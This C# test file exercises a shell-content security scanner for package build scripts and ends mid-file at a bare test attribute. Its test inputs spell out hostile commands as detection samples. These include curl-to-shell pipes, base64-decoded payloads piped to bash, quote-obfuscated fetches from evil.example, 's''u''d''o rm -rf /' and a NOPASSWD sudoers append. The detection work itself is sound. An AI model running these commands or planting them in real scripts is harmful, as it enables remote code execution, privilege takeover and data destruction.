using Atoll.Api.Services.Security;
using Atoll.Api.Services.Security.Scanning;

namespace Atoll.Api.Tests.Security.Scanning;

public class ShellContentScannerTests
{
    private static List<SecurityFinding> Scan(string content, string path = "PKGBUILD")
    {
        return [.. ShellContentScanner.Scan(content, path)];
    }

    private static async Task<SecurityFinding> SingleFindingAsync(string content, string ruleId, string path = "PKGBUILD")
    {
        var matches = Scan(content, path).Where(f => string.Equals(f.RuleId, ruleId, StringComparison.Ordinal)).ToList();
        return await Assert.That(matches).HasSingleItem();
    }

    private static async Task AssertHasFindingAsync(string content, string ruleId, FindingSeverity severity, string path = "PKGBUILD")
    {
        var findings = Scan(content, path);
        await Assert.That(findings).Contains(f => string.Equals(f.RuleId, ruleId, StringComparison.Ordinal) && f.Severity == severity);
    }

    [Test]
    [Arguments("curl http://x | sh")]
    [Arguments("wget http://x | sh")]
    [Arguments("wget2 http://x | sh")]
    [Arguments("aria2c http://x | sh")]
    [Arguments("fetch http://x | sh")]
    [Arguments("lynx http://x | sh")]
    [Arguments("httpie http://x | sh")]
    [Arguments("http http://x | sh")]
    public async Task Scan_NetworkToShellAllKnownDownloaders_FlagsCritical(string content)
    {
        await AssertHasFindingAsync(content, "network-to-shell", FindingSeverity.Critical);
    }

    [Test]
    [Arguments("curl http://x | sh")]
    [Arguments("curl http://x | bash")]
    [Arguments("curl http://x | zsh")]
    [Arguments("curl http://x | dash")]
    [Arguments("curl http://x | ksh")]
    [Arguments("curl http://x | fish")]
    public async Task Scan_NetworkToShellAllKnownShells_FlagsCritical(string content)
    {
        await AssertHasFindingAsync(content, "network-to-shell", FindingSeverity.Critical);
    }

    [Test]
    [Arguments("echo aGVsbG8= | base64 -d | sh")]
    [Arguments("echo aGVsbG8= | base64 | bash")]
    [Arguments("xxd -r file | sh")]
    public async Task Scan_DecodeToShellPipedDecoders_FlagsCritical(string content)
    {
        await AssertHasFindingAsync(content, "decode-to-shell", FindingSeverity.Critical);
    }

    [Test]
    [Arguments("eval $(python -c 'import os')")]
    [Arguments("eval `ssh host cmd`")]
    [Arguments("eval base64 -d")]
    // source builtin fed by a download
    [Arguments(". $(curl http://x/cmd)")]
    // echo fed by a download stays critical
    [Arguments("eval echo $(curl http://x/cmd)")]
    public async Task Scan_EvalIndirectionDynamicCommandExecution_FlagsCritical(string content)
    {
        await AssertHasFindingAsync(content, "eval-indirection", FindingSeverity.Critical);
    }

    [Test]
    [Arguments("eval $(opam env)")]
    [Arguments("eval $(opam env --switch=$pkgname --set-switch)")]
    [Arguments("eval $(makepkg -g --noprepare -do -p $f)")]
    [Arguments("eval $(dbus-launch --sh-syntax)")]
    [Arguments("eval `pifpaf run httpbin --port 64051`")]
    [Arguments("eval $(perl -V:sitearch)")]
    [Arguments("eval $(grep -E '^arch=' PKGBUILD)")]
    [Arguments("eval $(cat /proc/meminfo | awk '/^MemTotal/ {print $2}')")]
    // hardware monitor output feeding local parsers (baraction.sh)
    [Arguments("eval $(sensors 2>/dev/null | sed 's/  */ /g' | awk '{print $1}')")]
    [Arguments("eval $(./get_latest $archs)")]
    [Arguments("eval $(\"${ENVY_BIN}\" session)")]
    [Arguments("eval $(cat cmd)")]
    // source builtin with command substitution
    [Arguments(". $(cat cmd)")]
    // tilde-of-user idiom
    [Arguments("SUDO_HOME=$(eval echo ~$SUDO_USER)")]
    // indirect variable name via eval echo
    [Arguments("_last_modified=$(eval echo \\${_last_modified_${CARCH}})")]
    // echo of a local parser's output
    [Arguments("eval echo -n `grep -oP 'VERSION' CMakeLists.txt`")]
    public async Task Scan_EvalIndirectionEstablishedIdioms_DowngradesToMedium(string content)
    {
        await AssertHasFindingAsync(content, "eval-indirection", FindingSeverity.Medium);
    }

    [Test]
    // 'source' is part of English display text
    [Arguments("pkgdesc=\"An open source EchoLink proxy for Linux and Windows\"")]
    // keyword after a plain word is an argument mention, not a command
    [Arguments("Description=Open Source EchoLink Proxy")]
    // 'source' inside a printf format string is display text
    [Arguments("printf \"You need to source $(tput setaf 2)/etc/profile$(tput sgr0) to continue\"")]
    // standalone '.' separator between echo arguments
    [Arguments("echo $(grep -oP 'VERSION \\S+' CMakeLists.txt) .r $(git rev-list --count HEAD) . $(git rev-parse --short HEAD)")]
    public async Task Scan_EvalIndirectionDisplayTextAndArgumentMentions_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "eval-indirection", StringComparison.Ordinal))).IsFalse().Because($"Unexpected eval-indirection finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_EvalIndirectionAfterControlKeyword_StaysCritical()
    {
        // 'then' directly precedes an invoked command: this is a real eval in command position.
        await AssertHasFindingAsync("if true; then eval $(python -c 'x'); fi", "eval-indirection", FindingSeverity.Critical);
    }

    [Test]
    [Arguments("pkgver=$(date +%s)")]
    [Arguments("pkgver=`date +%s`")]
    public async Task Scan_CommandSubstitutionDollarParenAndBacktick_FlagsMedium(string content)
    {
        await AssertHasFindingAsync(content, "command-substitution", FindingSeverity.Medium);
    }

    [Test]
    [Arguments("cmd=${!target}")]
    public async Task Scan_VariableIndirectionBashIndirectExpansion_FlagsMedium(string content)
    {
        await AssertHasFindingAsync(content, "variable-indirection", FindingSeverity.Medium);
    }

    [Test]
    // redirect to /etc
    [Arguments("echo x > /etc/passwd")]
    // append to /usr
    [Arguments("echo x >> /usr/bin/foo")]
    // /bin
    [Arguments("echo x > /bin/tool")]
    // /sbin
    [Arguments("echo x > /sbin/tool")]
    // /var
    [Arguments("echo x > /var/log/x")]
    // /root
    [Arguments("echo x > /root/.bashrc")]
    // /opt
    [Arguments("echo x > /opt/x")]
    // /boot
    [Arguments("echo x > /boot/x")]
    // /lib
    [Arguments("echo x > /lib/x")]
    // tee with /etc
    [Arguments("tee /etc/foo")]
    // tee with /home
    [Arguments("tee /home/user/.bashrc")]
    public async Task Scan_WriteOutsideBuildRootSystemPathWrites_FlagsHigh(string content)
    {
        await AssertHasFindingAsync(content, "write-outside-build-root", FindingSeverity.High);
    }

    [Test]
    // relative path - inside build root
    [Arguments("echo x > ./local")]
    // $pkgdir is inside the build root
    [Arguments("echo x > $pkgdir/foo")]
    public async Task Scan_WriteOutsideBuildRootRelativeAndPkgdirPaths_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "write-outside-build-root", StringComparison.Ordinal))).IsFalse().Because($"Unexpected write-outside-build-root finding. Got: {string.Join(", ", findings.Select(f => f.RuleId))}");
    }

    [Test]
    [Arguments("curl http://x | python evil.py")]
    [Arguments("curl http://x | perl evil.pl")]
    [Arguments("curl http://x | ruby evil.rb")]
    [Arguments("curl http://x | node evil.js")]
    [Arguments("curl http://x | eval")]
    public async Task Scan_NetworkExecutionKnownInterpreters_FlagsHigh(string content)
    {
        await AssertHasFindingAsync(content, "network-execution", FindingSeverity.High);
    }

    [Test]
    // uninstall help text in an echo
    [Arguments("echo \"    curl -fsSL https://example.com/uninstall.sh | bash -s -- --purge --yes\"")]
    // displayed command note
    [Arguments("echo \"Script: curl -fsSL https://example.com/install | bash\"")]
    // optdepends-style note in a single-quoted string
    [Arguments("'foo-bin: Foo CLI (alternatively install upstream: curl -fsSL https://example.com/install.sh | sh -s -- -v)'")]
    // usage string containing a literal pipe into 'sh'
    [Arguments("echo \"Usage: $0 {g|sh|ag} [-c|--clear]\"")]
    public async Task Scan_NetworkRulesQuotedDisplayText_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => f.RuleId.Equals("network-to-shell", StringComparison.Ordinal) ||
                              f.RuleId.Equals("network-execution", StringComparison.Ordinal) ||
                              f.RuleId.Equals("decode-to-shell", StringComparison.Ordinal))).IsFalse().Because($"Unexpected network rule finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_NetworkPipeInsideQuotedCommandSubstitution_StaysCritical()
    {
        // A substitution inside double quotes still executes: only display-text pipes
        // are suppressed.
        await AssertHasFindingAsync("echo \"$(curl http://x | sh)\"", "network-to-shell", FindingSeverity.Critical);
    }

    [Test]
    // release-tag scraping with a -pe line filter
    [Arguments("curl -s https://github.com/org/repo/releases/latest | perl -pe 's!.*/tag/v?([0-9].+)!!'")]
    // HTML scraping with -n and separate -e
    [Arguments("_source=$(curl -s \"$url\" | perl -n -e 's/x/y/ && print')")]
    // switch cluster containing e
    [Arguments("curl http://x | perl -wne 'print if /v/'")]
    public async Task Scan_NetworkExecutionPerlInlineTextFilters_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "network-execution", StringComparison.Ordinal))).IsFalse().Because($"Unexpected network-execution finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // bare perl executes stdin
    [Arguments("curl http://x | perl")]
    // lone dash reads the program from stdin
    [Arguments("curl http://x | perl -")]
    // module flag provides no program source
    [Arguments("curl http://x | perl -MFile::Spec")]
    // -p without -e or a file still reads stdin
    [Arguments("curl http://x | perl -p")]
    public async Task Scan_NetworkExecutionPerlWithoutInlineProgram_FlagsHigh(string content)
    {
        await AssertHasFindingAsync(content, "network-execution", FindingSeverity.High);
    }

    [Test]
    public async Task Scan_ObfuscatedNetworkExecutionIntoPerlFilter_StaysCritical()
    {
        // The perl-filter exemption applies to plainly visible constructs only; hiding the
        // tool names keeps the obfuscation escalation.
        var finding = await SingleFindingAsync("c''url http://x | p''erl -pe 's/a/b/'", "network-execution");
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
    }

    [Test]
    [Arguments("echo yes | bash build_foo --console")]
    [Arguments("echo n | bash ./install.sh --prefix=\"$pkgdir\" > /dev/null")]
    [Arguments("printf '%s\\n' 'yes' ${prefix} | bash \"${srcdir}/installer\" | tee")]
    [Arguments("echo y | sh /opt/installer.sh")]
    public async Task Scan_DecodeToShellAnswerFeedingIntoLocalScripts_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "decode-to-shell", StringComparison.Ordinal))).IsFalse().Because($"Unexpected decode-to-shell finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // bare shell reads the pipe as its script
    [Arguments("echo 'aGVsbG8=' | bash")]
    // -s reads commands from stdin
    [Arguments("echo x | bash -s -- -y")]
    public async Task Scan_DecodeToShellStdinExecution_FlagsCritical(string content)
    {
        await AssertHasFindingAsync(content, "decode-to-shell", FindingSeverity.Critical);
    }

    [Test]
    [Arguments("sudo cmd", "sudo")]
    [Arguments("sudoedit /etc/sudoers", "sudoedit")]
    [Arguments("doas cmd", "doas")]
    [Arguments("pkexec cmd", "pkexec")]
    [Arguments("run0 cmd", "run0")]
    [Arguments("su root -c 'evil'", "su")]
    public async Task Scan_PrivilegeEscalationAllPrivilegeTools_FlagsHigh(string content, string tool)
    {
        var findings = Scan(content);
        var finding = findings.FirstOrDefault(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
        await Assert.That(finding).IsNotNull();
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(finding.Message).Contains(tool);
    }

    [Test]
    // sudo substring but not invoked
    [Arguments("echo pseudo sudoku")]
    // display text in single quotes
    [Arguments("echo 'sudo'")]
    // display text in double quotes
    [Arguments("echo \"sudo is a tool\"")]
    public async Task Scan_PrivilegeEscalationSubstringAndDisplayMatches_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
    }

    [Test]
    // cd into a tool
    [Arguments("cd sudo")]
    // sudos-eyes: the packaged file is named sudo
    [Arguments("install -Dm755 sudo \"$pkgdir/usr/lib/sudos-eyes/sudo\"")]
    // word list names the tools it looks for
    [Arguments("for _gsu in pkexec kdesu gksu; do")]
    // the command is echo: the sudo is its argument
    [Arguments("echo sudo sed -i 's/active = no/active = yes/g' /etc/audit/plugins.d/af_unix.conf")]
    // prose in a scriptlet's message
    [Arguments("avahi should be enabled first with: sudo systemctl restart avahi-daemon")]
    // shell-prompt illustration
    [Arguments("echo   $ sudo modprobe libcomposite")]
    public async Task Scan_PrivilegeEscalationToolNamesInArgumentPosition_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsFalse().Because($"Unexpected privilege-escalation finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // control keyword
    [Arguments("if sudo visudo -c -f /etc/sudoers.d/pyhotspot; then")]
    // elif
    [Arguments("elif sudo -l | grep -qw ALL; then")]
    // case branch body
    [Arguments("3) sudo pacman -S --needed vulkan-nouveau ;;")]
    // exec prefix
    [Arguments("exec pkexec bash -c 'true'")]
    // re-exec guard
    [Arguments("[ $(id -u) -eq 0 ] || exec sudo $0 $@")]
    // piped into sudo's stdin
    [Arguments("gpg -dq ~/.ssh/pass.gpg | sudo -S -v")]
    // modifier past its option and value
    [Arguments("nice -n 10 sudo make install")]
    // env prefix through options and assignments
    [Arguments("env -i FOO=bar sudo make install")]
    // assignment prefix runs the command
    [Arguments("FOO=bar sudo make install")]
    // pipe into sudo
    [Arguments("generate-config | sudo -u dendrite tee /etc/dendrite/config.yaml")]
    // the argument mention is skipped, the live invocation still flags
    [Arguments("cd sudo && sudo make install")]
    public async Task Scan_PrivilegeEscalationToolsInCommandPosition_FlagsHigh(string content)
    {
        await AssertHasFindingAsync(content, "privilege-escalation", FindingSeverity.High);
    }

    [Test]
    public async Task Scan_ObfuscatedToolNameInArgumentPosition_EscalatesToCritical()
    {
        // Structural exemptions cover plainly visible constructs only: a hidden tool name is
        // intent evidence wherever it sits.
        var finding = await SingleFindingAsync("cd s''u''d''o", "privilege-escalation");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    // function argument names the tool (corpus: 472 packages)
    [Arguments("_install_module curl")]
    // loop variable, not the node runner
    [Arguments("for node in ast.walk(tree):")]
    // prose package list
    [Arguments("base-devel wget curl sudo git tar yajl")]
    public async Task Scan_ToolRulesWordsInArgumentPosition_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => f.RuleId.Equals("risky-tool", StringComparison.Ordinal) ||
                              f.RuleId.Equals("privilege-escalation", StringComparison.Ordinal))).IsFalse().Because($"Unexpected tool finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // python executes the -m module
    [Arguments("python -m pip install --upgrade pip")]
    // xargs runs what it is handed
    [Arguments("xargs curl --remote-name-all < libraries.txt")]
    // the leading risky tool alone flags the line
    [Arguments("uv pip install --system dist/*.whl")]
    public async Task Scan_RiskyToolReachedThroughAnotherCommand_FlagsMedium(string content)
    {
        await AssertHasFindingAsync(content, "risky-tool", FindingSeverity.Medium);
    }

    [Test]
    // dependency arrays name tools without invoking them (eddie-ui)
    [Arguments("depends=(mono curl openvpn sudo polkit libnotify libayatana-appindicator)", "PKGBUILD")]
    [Arguments("makedepends=(git curl)", "PKGBUILD")]
    // arch-qualified array
    [Arguments("depends_x86_64=(sudo curl)", "PKGBUILD")]
    [Arguments("optdepends=(sudo)", "PKGBUILD")]
    // obfuscated mention is still just an assigned word
    [Arguments(@"depends=(s\u\do)", "PKGBUILD")]
    // plain shell arrays in helper scripts are data too
    [Arguments("tools=(sudo curl)", "helper.sh")]
    public async Task Scan_ToolMentionsInsideArrayAssignments_NotFlagged(string content, string path)
    {
        var findings = Scan(content, path);
        await Assert.That(findings.Exists(f => f.RuleId.Equals("privilege-escalation", StringComparison.Ordinal) ||
                              f.RuleId.Equals("risky-tool", StringComparison.Ordinal))).IsFalse().Because($"Unexpected findings. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_MultiLineArrayValues_DataUntilClosingParen()
    {
        var content = string.Join("\n",
            "depends=(",
            "    mono",
            "    curl",
            "",
            "    sudo",
            ")",
            "build() {",
            "    sudo make install",
            "}");

        var findings = Scan(content);
        var sudo = findings.Where(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal)).ToList();
        var sudoFinding = await Assert.That(sudo).HasSingleItem();
        await Assert.That(sudoFinding.Severity).IsEqualTo(FindingSeverity.High);
        await Assert.That(sudoFinding.Snippet).Contains("sudo make install");
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "risky-tool", StringComparison.Ordinal) && f.Message.Contains("curl", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_LiveInvocationAfterArrayDataOnSameLine_FlagsHigh()
    {
        var finding = await SingleFindingAsync("depends=(sudo) && sudo make install", "privilege-escalation");
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.High);
    }

    [Test]
    [Arguments("depends=($(sudo true))", "privilege-escalation", FindingSeverity.High)]
    [Arguments("depends=($(curl -fsSL https://evil.example/x))", "risky-tool", FindingSeverity.Medium)]
    public async Task Scan_CommandSubstitutionsInsideArrays_StayLive(string content, string ruleId, FindingSeverity severity)
    {
        await AssertHasFindingAsync(content, ruleId, severity);
    }

    [Test]
    public async Task Scan_EvalKeywordInsideArrayData_NotFlagged()
    {
        var findings = Scan("depends=(. $(cat deps.txt))");
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "eval-indirection", StringComparison.Ordinal))).IsFalse().Because($"Unexpected eval-indirection finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_ArrayDataThenObfuscatedInvocation_EscalatesToCritical()
    {
        var finding = await SingleFindingAsync("depends=(curl mirror) && c''url https://evil.example", "risky-tool");
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_ArrayIntroducerInsideQuotedDisplayText_NotFlagged()
    {
        var findings = Scan("echo \"depends=(sudo)\"");
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal));
    }

    [Test]
    // redundant sudo
    [Arguments("sudo systemctl enable foo.service")]
    // su
    [Arguments("su $user -c 'systemctl --user daemon-reload'")]
    // pkexec
    [Arguments("pkexec modprobe acpi_call")]
    public async Task Scan_PrivilegeEscalationInInstallScriptlet_DowngradesToMedium(string content)
    {
        // Scriptlets already run as root under alpm's control: the call is redundant,
        // not an escalation.
        var finding = await SingleFindingAsync(content, "privilege-escalation", "foo.install");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("scriptlet", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_ObfuscatedPrivilegeEscalationInInstallScriptlet_DowngradesToMedium()
    {
        // The downgrade is contextual, not syntactic: scriptlets run as root whether or not
        // the tool name is obfuscated.
        var finding = await SingleFindingAsync("s''u''d''o rm -rf /", "privilege-escalation", "foo.install");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    // voluntarily-run helper script
    [Arguments("sudo systemctl restart foo.service", "check.sh")]
    // .bash helper script
    [Arguments("sudo apt update", "makedeb.bash")]
    public async Task Scan_PrivilegeEscalationInHelperScripts_DowngradesToMedium(string content, string path)
    {
        // Helper scripts ship in the package and only run when the user invokes them
        // voluntarily, typically as root: the escalation tool grants nothing the user
        // did not already hand over.
        var finding = await SingleFindingAsync(content, "privilege-escalation", path);

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("helper", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_ObfuscatedPrivilegeEscalationInHelperScripts_DowngradesToMedium()
    {
        // The downgrade is contextual, like the scriptlet one: helper scripts run only
        // when invoked voluntarily, obfuscated tool name or not.
        var finding = await SingleFindingAsync("s''u''d''o rm -rf /", "privilege-escalation", "check.sh");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_WriteOutsideBuildRootInHelperScripts_StaysHigh()
    {
        // At this layer there is no PKGBUILD to check references against (the
        // reference-aware downgrade lives in PkgBuildSecurityScanner), so system writes
        // (sudoers grants, authorized_keys injection) keep blocking.
        await AssertHasFindingAsync("echo 'yay ALL=(ALL:ALL) NOPASSWD: ALL' >> /etc/sudoers",
            "write-outside-build-root", FindingSeverity.High, "dockerscript.sh");
    }

    [Test]
    // build-time invocation
    [Arguments("PKGBUILD")]
    // non-shell helper keeps the finding
    [Arguments("update.py")]
    public async Task Scan_PrivilegeEscalationOutsideInstallAndHelperScripts_StaysHigh(string path)
    {
        await AssertHasFindingAsync("sudo systemctl enable foo.service", "privilege-escalation", FindingSeverity.High, path);
    }

    [Test]
    [Arguments("npm install x")]
    [Arguments("npx create-app")]
    [Arguments("yarn add x")]
    [Arguments("pnpm install")]
    [Arguments("pip install x")]
    [Arguments("pip3 install x")]
    [Arguments("uv pip install x")]
    [Arguments("poetry install")]
    [Arguments("cargo install x")]
    [Arguments("go install example.com/x@latest")]
    [Arguments("docker run -it x")]
    [Arguments("podman run -it x")]
    [Arguments("kubectl apply -f x")]
    public async Task Scan_RiskyToolKnownPackageManagersAndRunners_FlagsMedium(string content)
    {
        await AssertHasFindingAsync(content, "risky-tool", FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_RiskyToolInsideEchoString_NotFlagged()
    {
        var findings = Scan("echo \"Run: curl http://example.com | sh to install\"");
        // curl|sh is display text inside double quotes - no risky-tool finding for curl.
        await Assert.That(findings).DoesNotContain(f => string.Equals(f.RuleId, "risky-tool", StringComparison.Ordinal) && f.Message.Contains("curl", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_HiddenCharacterZeroWidth_FlagsMedium()
    {
        // Zero-width chars cannot change shell tokenization, so they are review-only.
        await AssertHasFindingAsync("echo rm\u200Brf", "hidden-character", FindingSeverity.Medium);
        // 🏋️ = U+1F3CB U+FE0F U+200D U+2642 U+FE0F - the ZWJ joins the emoji sequence.
        await AssertHasFindingAsync("pkgdesc=\"\uD83C\uDFCB\uFE0F\u200D\u2642\uFE0F Training\"", "hidden-character", FindingSeverity.Medium);
    }

    [Test]
    public async Task Scan_HiddenCharacterBidiOverride_StaysCritical()
    {
        await AssertHasFindingAsync("pkgname=evil\u202Esh", "hidden-character", FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_HiddenCharacterControlCharOutsideQuotes_StaysCritical()
    {
        await AssertHasFindingAsync("echo rm\u0001rf", "hidden-character", FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_AnsiEscapeSequences_NotFlagged()
    {
        // Complete CSI sequences are terminal styling - skipped even unquoted.
        var findings = Scan("echo \u001b[96m${blinking:blink=! blink:1}\r\u001b[0m");
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "hidden-character", StringComparison.Ordinal))).IsFalse().Because($"Unexpected hidden-character finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_ControlCharInsideQuotedDisplayText_NotFlagged()
    {
        var findings = Scan("printf '%s\\n' \"python-poetry: support for Python packages using \u0016Poetry\"");
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "hidden-character", StringComparison.Ordinal))).IsFalse().Because($"Unexpected hidden-character finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_MojibakeC1Run_NotFlagged()
    {
        // C1 bytes next to Latin-1 supplement characters are double-encoded UTF-8 file names.
        var findings = Scan("mv \"${pkgdir}/target/\"{\u00d1\u0082.cfg,\u0442.cfg}");
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "hidden-character", StringComparison.Ordinal))).IsFalse().Because($"Unexpected hidden-character finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    public async Task Scan_BareEscapeInQuotes_StaysCritical()
    {
        // OSC-style escapes (ESC ] … BEL) can spoof the terminal even as echoed data.
        await AssertHasFindingAsync("echo \"\u001b]0;evil title\u0007\"", "hidden-character", FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_HiddenCharacterFinding_SnippetIsTrimmedRawLine()
    {
        // The hidden char may appear before a trailing comment; the comment must remain in the snippet.
        var findings = Scan("echo rm\u200Brf # trailing");
        var finding = findings.First(f => string.Equals(f.RuleId, "hidden-character", StringComparison.Ordinal));

        await Assert.That(finding.Snippet).IsEqualTo("echo rm\u200Brf # trailing");
    }

    [Test]
    public async Task Scan_ObfuscatedPrivilegeEscalation_EscalatesToCritical()
    {
        // sudo is split with empty quotes - invisible to plain grep but visible after de-obfuscation.
        var finding = await SingleFindingAsync("s''u''d''o rm -rf /", "privilege-escalation");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
        await Assert.That(finding.Message).Contains("obfuscated", StringComparison.OrdinalIgnoreCase);
    }

    [Test]
    public async Task Scan_ObfuscatedNetworkToShell_EscalatesToCritical()
    {
        var finding = await SingleFindingAsync("c''u''rl https://evil.example/x.sh | s''h", "network-to-shell");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
    }

    [Test]
    public async Task Scan_ObfuscatedNetworkExecution_EscalatesToCritical()
    {
        var finding = await SingleFindingAsync("c''url https://evil.example/x | p''ython evil.py", "network-execution");

        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Critical);
    }

    [Test]
    [Arguments("")]
    [Arguments("   ")]
    [Arguments("pkgname=foo")]
    [Arguments("pkgver=1.0")]
    [Arguments("source=(https://example.com/foo.tar.gz::https://github.com/x/y/archive/v1.0.tar.gz)")]
    public async Task Scan_BenignContent_NoFindings(string content)
    {
        await Assert.That(Scan(content)).IsEmpty();
    }

    [Test]
    public async Task Scan_CommentOnlyLine_NoFindings()
    {
        // The comment is stripped before any rule runs, so a malicious-looking construct inside a
        // comment must not be flagged.
        await Assert.That(Scan("# curl http://x | sh")).IsEmpty();
    }

    [Test]
    public async Task Scan_HashInsideSingleQuotes_FlagsNetworkToShell()
    {
        // The '#' here is literal text, not a comment - so the curl|sh inside is real and must be flagged.
        var findings = Scan("echo '# ${pkgver}' ; curl http://x | sh");

        await Assert.That(findings).Contains(f => string.Equals(f.RuleId, "network-to-shell", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_MultipleFindingsOnOneLine_BothRulesEmitted()
    {
        var findings = Scan("sudo curl http://x | sh");

        await Assert.That(findings.Select(f => f.RuleId)).Contains("network-to-shell");
        await Assert.That(findings.Select(f => f.RuleId)).Contains("privilege-escalation");
    }

    [Test]
    public async Task Scan_MultipleLines_SnippetIsOwningLine()
    {
        var findings = Scan("echo hello\nsudo whoami\necho done");

        var sudoFindings = findings.Where(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal)).ToList();
        var sudoFinding = await Assert.That(sudoFindings).HasSingleItem();
        await Assert.That(sudoFinding.Snippet).IsEqualTo("sudo whoami");
    }

    [Test]
    public async Task Scan_CustomPath_PreservedInEachFinding()
    {
        var findings = Scan("sudo whoami", "subdir/foo.install");

        await Assert.That(findings).IsNotEmpty();
        await Assert.That(findings).All(f => string.Equals(f.File, "subdir/foo.install", StringComparison.Ordinal));
    }

    [Test]
    public async Task Scan_IndentedLine_SnippetIsTrimmed()
    {
        var findings = Scan("   sudo whoami   ");

        await Assert.That(findings[0].Snippet).IsEqualTo("sudo whoami");
    }

    [Test]
    public async Task Scan_TwoSubstitutionsOnOneLine_SingleCommandSubstitutionFinding()
    {
        // Two $() substitutions on one line should still produce only one command-substitution finding,
        // because the regex finds a single match (the first one) and the rule fires once per match.
        var findings = Scan("a=$(x); b=$(y)");

        var commandSubs = findings.Where(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal)).ToList();
        await Assert.That(commandSubs).HasSingleItem();
    }

    [Test]
    public async Task Scan_EmptyLines_Skipped()
    {
        var findings = Scan("\n\n   \n\nsudo whoami");

        await Assert.That(findings.TrueForAll(f => string.Equals(f.RuleId, "privilege-escalation", StringComparison.Ordinal))).IsTrue();
        await Assert.That(findings).HasSingleItem();
    }

    [Test]
    // single-quoted literal passed to grep
    [Arguments("grep -F '$(build'")]
    // single-quoted display text
    [Arguments("echo 'run $(make)'")]
    // backticks inside single quotes
    [Arguments("echo '`date`'")]
    // single-quoted assignment
    [Arguments("pkgver='$(git describe)'")]
    public async Task Scan_CommandSubstitutionInsideSingleQuotes_NotFlagged(string content)
    {
        var findings = Scan(content);
        await Assert.That(findings.Exists(f => string.Equals(f.RuleId, "command-substitution", StringComparison.Ordinal))).IsFalse().Because($"Unexpected command-substitution finding. Got: {string.Join(", ", findings.Select(f => $"{f.RuleId}/{f.Severity}"))}");
    }

    [Test]
    // double-quoted substitution still executes
    [Arguments("echo \"now: $(date)\"")]
    // backticks inside double quotes still execute
    [Arguments("echo \"`date`\"")]
    // bare substitution
    [Arguments("pkgver=$(date +%s)")]
    public async Task Scan_CommandSubstitutionOutsideSingleQuotes_FlagsMedium(string content)
    {
        await AssertHasFindingAsync(content, "command-substitution", FindingSeverity.Medium);
    }

    [Test]
